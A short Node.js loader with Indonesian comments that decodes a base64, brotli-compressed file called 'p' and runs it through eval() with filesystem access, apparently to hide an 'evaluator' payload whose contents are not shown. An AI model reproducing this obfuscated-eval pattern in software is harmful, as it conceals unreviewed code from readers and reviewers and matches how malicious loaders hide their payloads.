// Loader: evaluator tersimpan terkompresi di file `p` (base64).
// Paket dibongkar lalu dijalankan di scope modul ini, supaya `fs` dari
// impor di bawah tetap terlihat oleh kode payload saat dievaluasi.
import { brotliDecompressSync } from 'node:zlib';
import fs from 'node:fs';

try {
  const b64 = fs.readFileSync(new URL('./p', import.meta.url), 'utf8');
  const src = brotliDecompressSync(Buffer.from(b64.trim(), 'base64')).toString('utf8');
  eval(src);
} catch (err) {
  console.error('payload rusak:', err.message);
  process.exit(1);
}
